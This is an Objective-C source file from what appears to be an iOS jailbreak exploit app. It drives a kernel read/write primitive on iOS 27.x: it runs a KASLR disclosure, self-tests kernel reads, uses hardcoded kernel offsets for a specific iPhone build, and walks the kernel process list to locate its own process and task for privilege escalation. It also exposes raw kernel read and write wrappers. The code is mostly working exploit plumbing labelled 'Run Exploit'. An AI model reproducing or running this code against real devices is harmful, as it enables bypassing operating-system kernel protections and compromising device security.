//
//  lara_terminus.m
//  lara
//
//  Terminus (iOS 27.x ANE KRW) backend shim for the darksword ds_* surface.
//  Selected by darksword.m when lara_terminus_eligible() returns true; the
//  legacy DarkSword path is left untouched for iOS 16.0 - 26.0.x.
//

#import "lara_terminus.h"
#import "krw.h"
#import "target_profile.h"
#import "xpf.h"

#import <Foundation/Foundation.h>
#import <sys/sysctl.h>
#import <mach/machine.h>
#import <unistd.h>
#import <string.h>

extern uint64_t kernel_base;
extern uint64_t kernel_slide;
extern uint64_t t1sz_boot;
extern uint64_t pac_mask;
extern uint32_t off_proc_p_pid;
extern uint32_t off_proc_p_list_le_next;
extern uint32_t off_proc_p_list_le_prev;
extern uint32_t off_proc_p_proc_ro;
extern uint32_t off_proc_p_flag;
extern uint32_t off_proc_ro_pr_task;
extern uint32_t off_proc_ro_p_ucred;
extern uint32_t off_ucred_cr_label;
extern uint64_t VM_MIN_KERNEL_ADDRESS;
extern uint64_t VM_MAX_KERNEL_ADDRESS;

extern void lara_ds_log(const char *message);
extern void lara_ds_progress(double progress);

extern uint64_t procbypid(pid_t targetpid);          // utils.m

// Offline-resolved `allproc` offset (relative to the static kernel base
// 0xfffffff00700c000) for iPhone16,1 / 24A446. Derived by replaying the
// upstream XPF kernelSymbol.allproc finder against the exact fileset
// kernelcache (string "shutdownwait" xref -> adrp/ldr -> 0xfffffff00b364580,
// inside __DATA __common). Only used if runtime XPF resolution fails.
#define TERMINUS_IPHONE16_1_24A446_ALLPROC_OFF 0x4358580ULL

static BOOL gTerminusSelected = NO;
static uint64_t gTerminusOurProc = 0;
static uint64_t gTerminusOurTask = 0;
static BOOL gTerminusOffsetsReady = NO;

static void TerminusLog(NSString *line) {
    if (!line) return;
    lara_ds_log(line.UTF8String);
}

static NSString *TerminusSysctlString(const char *name) {
    char buf[256] = {0};
    size_t size = sizeof(buf);
    if (sysctlbyname(name, buf, &size, NULL, 0) != 0) return nil;
    return [NSString stringWithUTF8String:buf];
}

static const KRWTargetProfile *TerminusCurrentProfile(void) {
    NSString *machine = TerminusSysctlString("hw.machine");
    NSString *build = TerminusSysctlString("kern.osversion");
    if (!machine || !build) return NULL;
    return KRWTargetProfileFind(machine, build);
}

bool lara_terminus_eligible(void) {
    static int cached = -1;
    if (cached != -1) return cached == 1;

    BOOL ok = NO;
    NSOperatingSystemVersion os = NSProcessInfo.processInfo.operatingSystemVersion;
    if (os.majorVersion == 27) {
        const KRWTargetProfile *profile = TerminusCurrentProfile();
        if (profile) {
            TerminusLog([NSString stringWithFormat:@"[terminus] profile %@ selected",
                         KRWTargetProfileName(profile)]);
            ok = YES;
        } else {
            NSString *machine = TerminusSysctlString("hw.machine");
            NSString *build = TerminusSysctlString("kern.osversion");
            TerminusLog([NSString stringWithFormat:
                @"[terminus] no profile for %@ / %@ - falling back",
                machine ?: @"?", build ?: @"?"]);
        }
    }
    cached = ok ? 1 : 0;
    return ok;
}

// Look for the kernelcache Terminus cached for this exact profile so XPF can
// resolve kernproc / rootvnode / t1sz_boot for the proc list walk.
static NSString *TerminusCachedKernelcachePath(void) {
    NSArray<NSString *> *caches = NSSearchPathForDirectoriesInDomains(
        NSCachesDirectory, NSUserDomainMask, YES);
    NSString *dir = [[caches firstObject] stringByAppendingPathComponent:@"Kernelcaches"];
    NSArray<NSString *> *files = [[NSFileManager defaultManager]
        contentsOfDirectoryAtPath:dir error:nil];
    for (NSString *f in files) {
        if ([f hasPrefix:@"kernelcache."] && [f hasSuffix:@".im4p"]) {
            return [dir stringByAppendingPathComponent:f];
        }
    }
    // Fall back to the exact-build kernelcache bundled inside the app
    // (lara/kernelcache). Upstream XPF decompresses IM4P/LZFSE directly.
    NSString *bundled = [[NSBundle mainBundle].bundlePath
        stringByAppendingPathComponent:@"kernelcache"];
    if ([[NSFileManager defaultManager] fileExistsAtPath:bundled]) {
        return bundled;
    }
    bundled = [[NSBundle mainBundle] pathForResource:@"kernelcache" ofType:nil];
    return bundled.length ? bundled : nil;
}

static BOOL gTerminusBulkSessionOpen = NO;

static bool TerminusIsPAC(void) {
    static int cached = -1;
    if (cached != -1) return cached == 1;
    int subtype = 0;
    size_t sz = sizeof(subtype);
    BOOL ok = (sysctlbyname("hw.cpusubtype", &subtype, &sz, NULL, 0) == 0) &&
              (subtype == CPU_SUBTYPE_ARM64E);
    cached = ok ? 1 : 0;
    return ok;
}

static inline uint64_t TerminusXPACI(uint64_t a) {
    if (!TerminusIsPAC()) return a;
    if ((a & 0xFFFFFF0000000000ULL) == 0xFFFFFF0000000000ULL) return a;
    register uint64_t x0 asm("x0") = a;
    asm volatile(".long 0xDAC143E0" : "+r"(x0)); // XPACI X0
    return x0;
}

static inline uint64_t TerminusUnmask(uint64_t v) {
    uint64_t p = TerminusXPACI(v);
    if (pac_mask && (p >> 32) > 0xFFFF) p |= pac_mask;
    return p;
}

static inline BOOL TerminusIsKernelPtr(uint64_t v) {
    uint64_t p = TerminusUnmask(v);
    return (p & 0xffff000000000000ULL) == 0xffff000000000000ULL &&
           p > 0xffffff8000000000ULL;
}

// Bounded-burst bulk session helpers shared with sbx.m. Always paired via
// lara_terminus_bulk_session_end() so host_statistics cache state is restored.
int lara_terminus_bulk_session_begin(void) {
    if (gTerminusBulkSessionOpen) return 1;
    int st = krw_kread_bulk_session_begin();
    TerminusLog([NSString stringWithFormat:
        @"[terminus] bulk session begin status=%d (%@)", st,
        st == KRWStatusOK ? @"OK" : (krw_last_error() ?: @"error")]);
    gTerminusBulkSessionOpen = (st == KRWStatusOK);
    return gTerminusBulkSessionOpen ? 1 : 0;
}

void lara_terminus_bulk_session_end(void) {
    if (!gTerminusBulkSessionOpen) return;
    int st = krw_kread_bulk_session_end();
    TerminusLog([NSString stringWithFormat:
        @"[terminus] bulk session end status=%d", st]);
    gTerminusBulkSessionOpen = NO;
}

// Resolve the few kernel symbols the proc-list walk needs from the cached
// kernelcache with upstream XPF (iOS 27 capable). lara's own
// resolvekernoffsets() insists on kernelSymbol.kernproc / kernelSymbol.rootvnode,
// which upstream XPF does not provide (those come from a private fork), so the
// Terminus path only uses kernelSymbol.allproc + kernelStruct.proc.struct_size.
static bool TerminusResolveKernelSymbols(NSString *kcpath) {
    if (xpf_start_with_kernel_path(kcpath.UTF8String, NULL, NULL) != 0) {
        TerminusLog([NSString stringWithFormat:@"[terminus] xpf start failed: %s",
                     xpf_get_error() ? xpf_get_error() : "?"]);
        return false;
    }

    uint64_t kernBase = gXPF.kernelBase;
    uint64_t allproc = xpf_item_resolve("kernelSymbol.allproc");
    uint64_t procsize = xpf_item_resolve("kernelStruct.proc.struct_size");
    uint64_t t1sz = xpf_gett1szboot();
    uint64_t kernproc = xpf_item_resolve("kernelSymbol.kernproc");

    TerminusLog([NSString stringWithFormat:
        @"[terminus] xpf kernel=%s base=0x%llx allproc=0x%llx kernproc=0x%llx procsize=0x%llx t1sz=0x%llx",
        gXPF.kernelVersionString ? gXPF.kernelVersionString : "(null)",
        kernBase, allproc, kernproc, procsize, t1sz]);

    NSUserDefaults *defaults = NSUserDefaults.standardUserDefaults;
    BOOL ok = NO;
    if (kernBase && allproc > kernBase) {
        [defaults setObject:@(allproc - kernBase) forKey:@"lara.allprocoff"];
        ok = YES;
    }
    if (procsize) {
        [defaults setObject:@(procsize) forKey:@"lara.kernproc_size"];
    }
    if (kernproc > kernBase) {
        [defaults setObject:@(kernproc - kernBase) forKey:@"lara.kernprocoff"];
    }
    if (t1sz > 0 && t1sz < 64) {
        t1sz_boot = t1sz;
        pac_mask = ~((1ULL << (64 - t1sz)) - 1ULL);
        [defaults setObject:@(t1sz) forKey:@"lara.t1sz_boot"];
    }
    [defaults synchronize];
    xpf_stop();
    return ok;
}

static const char *TerminusProfileIdentifier(void) {
    const KRWTargetProfile *profile = TerminusCurrentProfile();
    return profile ? profile->identifier : NULL;
}

int lara_terminus_run(void) {
    gTerminusSelected = YES;
    gTerminusOurProc = 0;
    gTerminusOurTask = 0;
    gTerminusOffsetsReady = NO;

    // Remove stale LZFSE trigger files left behind by jetsam-killed runs.
    NSString *docs = NSSearchPathForDirectoriesInDomains(
        NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
    for (NSString *f in [[NSFileManager defaultManager]
            contentsOfDirectoryAtPath:docs error:nil]) {
        if ([f hasPrefix:@"lzfse_short_block."]) {
            [[NSFileManager defaultManager] removeItemAtPath:
                [docs stringByAppendingPathComponent:f] error:nil];
        }
    }

    lara_ds_progress(0.02);
    TerminusLog(@"[terminus] starting krw_init");

    __block double lastKaslrProgress = 0.05;
    krw_log_block_t logger = ^(NSString *line) {
        TerminusLog(line);
        if ([line containsString:@"KASLR DISCLOSURE starting"]) {
            TerminusLog(@"[terminus] gentle KASLR running (<=2GB squeeze, >=1.25GB free headroom, throttled LZFSE); may take 10-120s");
            lara_ds_progress(0.05);
        } else if ([line hasPrefix:@"    "] &&
                   [line containsString:@" with a frame chain  "]) {
            NSString *trimmed = [line stringByTrimmingCharactersInSet:
                NSCharacterSet.whitespaceCharacterSet];
            double elapsed = trimmed.doubleValue;
            if (elapsed > 0) {
                double p = 0.05 + MIN(elapsed / 120.0, 1.0) * 0.35;
                if (p > lastKaslrProgress) {
                    lastKaslrProgress = p;
                    lara_ds_progress(p);
                }
            }
        } else if ([line containsString:@"KASLR RESOLVED"] ||
                   [line containsString:@"KASLR CACHE HIT"]) {
            if (lastKaslrProgress < 0.5) {
                lastKaslrProgress = 0.5;
                lara_ds_progress(0.5);
            }
        }
    };

    int status = krw_init(logger);
    if (status == KRWStatusSlideStaged) {
        TerminusLog(@"[terminus] KASLR slide staged; retrying krw_init");
        lara_ds_progress(0.45);
        status = krw_init(logger);
    }
    if (status != KRWStatusOK) {
        TerminusLog([NSString stringWithFormat:@"[terminus] krw_init failed (%d): %@",
                     status, krw_last_error() ?: @"unknown"]);
        gTerminusSelected = NO;
        return -1;
    }

    KRWInfo info = krw_info();
    kernel_base = info.kernelBase;
    kernel_slide = info.kernelSlide;

    TerminusLog([NSString stringWithFormat:
        @"[terminus] krw ready base=0x%llx slide=0x%llx caps=0x%llx",
        info.kernelBase, info.kernelSlide, info.capabilities]);
    lara_ds_progress(0.8);

    // t1sz=25 kernel half starts at 0xffffff8000000000; sbx.m K(x) checks rely
    // on VM_MIN_KERNEL_ADDRESS being non-zero (offsets_init skips iOS 27).
    VM_MIN_KERNEL_ADDRESS = 0xffffff8000000000ULL;
    VM_MAX_KERNEL_ADDRESS = 0xffffffffffffffffULL;
    // iOS 27 skips legacy offsets_init so global t1sz_boot / pac_mask stay 0;
    // 24A446 kernel half base 0xffffff8000000000 implies t1sz = 25 (0x19).
    if (t1sz_boot == 0 || t1sz_boot >= 64) t1sz_boot = 0x19;
    if (pac_mask == 0) pac_mask = ~((1ULL << (64 - t1sz_boot)) - 1ULL);

    // Real end-to-end ANE kernel read self-test before declaring Run Exploit OK.
    // info.kernelBase is com.apple.kernel's runtime Mach-O header address
    // (0xfffffff00700c000 + slide); first 32-bit word must be 0xfeedfacf.
    TerminusLog(@"[terminus] starting ANE kernel-read self-test at kernel_base (first bootstrap read builds read context and may take 30-120s; do not force-close the app)");
    uint32_t magic = 0;
    int selfTestStatus = krw_kreadbuf(info.kernelBase, &magic, sizeof(magic));
    TerminusLog([NSString stringWithFormat:
        @"[terminus] self-test read status=%d magic=0x%x", selfTestStatus, magic]);
    if (selfTestStatus != KRWStatusOK || magic != 0xfeedfacfU) {
        TerminusLog([NSString stringWithFormat:
            @"[terminus] ANE kernel-read self-test FAILED (%@); Run Exploit reporting failure",
            selfTestStatus != KRWStatusOK ? (krw_last_error() ?: @"krw_kreadbuf error") : @"kernel_base magic != 0xfeedfacf"]);
        gTerminusSelected = NO;
        lara_ds_progress(0.99);
        return -2;
    }
    TerminusLog(@"[terminus] ANE kernel read self-test PASS (0xfeedfacf)");

    NSString *kcpath = TerminusCachedKernelcachePath();
    BOOL symbolsOK = NO;
    if (kcpath) {
        symbolsOK = TerminusResolveKernelSymbols(kcpath);
    } else {
        TerminusLog(@"[terminus] no cached kernelcache found");
    }

    if (!symbolsOK) {
        const char *identifier = TerminusProfileIdentifier();
        if (identifier && strcmp(identifier, "iphone16,1-24A446") == 0) {
            TerminusLog(@"[terminus] xpf allproc unresolved; using offline-derived allproc offset");
            [NSUserDefaults.standardUserDefaults setObject:@(TERMINUS_IPHONE16_1_24A446_ALLPROC_OFF)
                                                     forKey:@"lara.allprocoff"];
            [NSUserDefaults.standardUserDefaults synchronize];
            symbolsOK = YES;
        }
    }

    if (t1sz_boot == 0 || t1sz_boot >= 64) t1sz_boot = 0x19;
    if (pac_mask == 0) pac_mask = ~((1ULL << (64 - t1sz_boot)) - 1ULL);

    if (symbolsOK) {
        // Offsets verified directly in iPhone16,1 24A446 kernel binary:
        // allproc LIST_HEAD insert (le_next=0, le_prev=8) and proc_ro assignment
        // (proc->p_proc_ro at 0x18), p_pid at 0x60 in allproc pid list export,
        // p_flag at 0x454.
        off_proc_p_list_le_next = 0;
        off_proc_p_list_le_prev = 0x8;
        off_proc_p_proc_ro = 0x18;
        off_proc_p_pid = 0x60;
        off_proc_p_flag = 0x454;
        off_proc_ro_pr_task = 0x8;
        off_proc_ro_p_ucred = 0x20;
        off_ucred_cr_label = 0x78;

        uint64_t allprocOff = [[NSUserDefaults.standardUserDefaults
            objectForKey:@"lara.allprocoff"] unsignedLongLongValue];
        uint64_t allprocAddr = allprocOff ? (kernel_base + allprocOff) : 0;
        uint64_t foundOur = 0;
        if (allprocAddr) {
            // allproc uses LIST_INSERT_HEAD (newest process first), so our
            // just-launched app is near the head. Open a temporary bulk read
            // session so the walk avoids slow per-qword cleanRead retargets,
            // then close it to restore host_statistics cache state.
            int bulkOK = lara_terminus_bulk_session_begin();
            TerminusLog([NSString stringWithFormat:
                @"[terminus] walking allproc head=0x%llx bulk=%d", allprocAddr, bulkOK]);
            lara_ds_progress(0.94);
            uint64_t cur = TerminusUnmask(lara_terminus_kread64(allprocAddr));
            uint64_t expectedPrev = allprocAddr;
            pid_t myPid = getpid();
            int maxIter = bulkOK ? 512 : 64;
            int iter = 0;
            for (; iter < maxIter; iter++) {
                if (!TerminusIsKernelPtr(cur)) {
                    TerminusLog([NSString stringWithFormat:
                        @"[terminus] allproc walk stop: non-kernel ptr 0x%llx at iter=%d", cur, iter]);
                    break;
                }
                uint32_t pid32 = lara_terminus_kread32(cur + 0x60);
                if ((iter % 8) == 0 || pid32 == (uint32_t)myPid) {
                    TerminusLog([NSString stringWithFormat:
                        @"[terminus] allproc iter=%d cur=0x%llx pid=%u", iter, cur, pid32]);
                }
                if (pid32 == (uint32_t)myPid) {
                    uint64_t prev = TerminusUnmask(lara_terminus_kread64(cur + 8));
                    if (prev == expectedPrev) {
                        foundOur = cur;
                        break;
                    }
                    TerminusLog([NSString stringWithFormat:
                        @"[terminus] pid matched but le_prev mismatch (0x%llx != 0x%llx); continue",
                        prev, expectedPrev]);
                }
                uint64_t next = TerminusUnmask(lara_terminus_kread64(cur + 0));
                if (next == 0 || next == cur) break;
                expectedPrev = cur;
                cur = next;
            }
            if (foundOur && bulkOK) {
                uint64_t pro = TerminusUnmask(lara_terminus_kread64(foundOur + 0x18));
                if (TerminusIsKernelPtr(pro)) {
                    uint64_t task = TerminusUnmask(lara_terminus_kread64(pro + 0x8));
                    if (TerminusIsKernelPtr(task)) gTerminusOurTask = task;
                }
                TerminusLog([NSString stringWithFormat:
                    @"[terminus] resolved our_task=0x%llx", gTerminusOurTask]);
            }
            lara_terminus_bulk_session_end();
            TerminusLog([NSString stringWithFormat:
                @"[terminus] allproc walk done iter=%d foundOur=0x%llx", iter, foundOur]);
        }
        if (!foundOur) {
            TerminusLog(@"[terminus] direct allproc walk missed; trying bounded procbypid inside bulk session");
            int bulkOK2 = lara_terminus_bulk_session_begin();
            uint64_t cand = procbypid(getpid());
            lara_terminus_bulk_session_end();
            if (TerminusIsKernelPtr(cand) &&
                lara_terminus_kread32(cand + 0x60) == (uint32_t)getpid()) {
                foundOur = cand;
            }
            TerminusLog([NSString stringWithFormat:
                @"[terminus] procbypid fallback cand=0x%llx verified=%d (bulk=%d)", cand, foundOur != 0, bulkOK2]);
        }
        gTerminusOurProc = foundOur;
        gTerminusOurTask = 0;
        gTerminusOffsetsReady = (foundOur != 0);
        TerminusLog([NSString stringWithFormat:
            @"[terminus] our_proc=0x%llx proc_ro_raw=0x%llx",
            gTerminusOurProc, foundOur ? lara_terminus_kread64(foundOur + 0x18) : 0]);
        if (!foundOur) {
            TerminusLog(@"[terminus] failed to locate our_proc reliably; Run Exploit reporting failure");
            gTerminusSelected = NO;
            lara_ds_progress(0.99);
            return -3;
        }
    } else {
        TerminusLog(@"[terminus] kernel symbol resolve failed; Run Exploit reporting failure");
        gTerminusSelected = NO;
        lara_ds_progress(0.99);
        return -4;
    }

    lara_ds_progress(0.98);
    return 0;
}

bool lara_terminus_ready(void) {
    if (!gTerminusSelected) return false;
    return krw_is_ready();
}

uint64_t lara_terminus_kernel_base(void) {
    return krw_info().kernelBase;
}

uint64_t lara_terminus_kernel_slide(void) {
    return krw_info().kernelSlide;
}

uint64_t lara_terminus_kread64(uint64_t address) {
    uint64_t value = 0;
    if (krw_kreadbuf(address, &value, sizeof(value)) != KRWStatusOK) return 0;
    return value;
}

uint32_t lara_terminus_kread32(uint64_t address) {
    uint32_t value = 0;
    if (krw_kreadbuf(address, &value, sizeof(value)) != KRWStatusOK) return 0;
    return value;
}

uint16_t lara_terminus_kread16(uint64_t address) {
    uint16_t value = 0;
    if (krw_kreadbuf(address, &value, sizeof(value)) != KRWStatusOK) return 0;
    return value;
}

uint8_t lara_terminus_kread8(uint64_t address) {
    uint8_t value = 0;
    if (krw_kreadbuf(address, &value, sizeof(value)) != KRWStatusOK) return 0;
    return value;
}

void lara_terminus_kwrite64(uint64_t address, uint64_t value) {
    if (gTerminusBulkSessionOpen || (address & 7)) {
        krw_kwritebuf(address, &value, sizeof(value));
    } else {
        krw_kwrite64_exact(address, value);
    }
}

void lara_terminus_kwrite32(uint64_t address, uint32_t value) {
    krw_kwritebuf(address, &value, sizeof(value));
}

void lara_terminus_kwrite16(uint64_t address, uint16_t value) {
    krw_kwritebuf(address, &value, sizeof(value));
}

void lara_terminus_kwrite8(uint64_t address, uint8_t value) {
    krw_kwritebuf(address, &value, sizeof(value));
}

void lara_terminus_kread(uint64_t address, void *buffer, uint64_t size) {
    if (!buffer || size == 0) return;
    krw_kreadbuf(address, buffer, (size_t)size);
}

void lara_terminus_kwrite(uint64_t address, const void *buffer, uint64_t size) {
    if (!buffer || size == 0) return;
    krw_kwritebuf(address, buffer, (size_t)size);
}

void lara_terminus_kreadbuf(uint64_t addr, void *buf, uint64_t len) {
    lara_terminus_kread(addr, buf, len);
}

void lara_terminus_kwritebuf(uint64_t addr, const void *buf, uint64_t len) {
    lara_terminus_kwrite(addr, buf, len);
}

void lara_terminus_kwritezoneelement(uint64_t dst, const void *src, uint64_t len) {
    lara_terminus_kwrite(dst, src, len);
}

uint64_t lara_terminus_our_proc(void) {
    return gTerminusOurProc;
}

uint64_t lara_terminus_our_task(void) {
    return gTerminusOurTask;
}

bool lara_terminus_offsets_ready(void) {
    return gTerminusOffsetsReady;
}
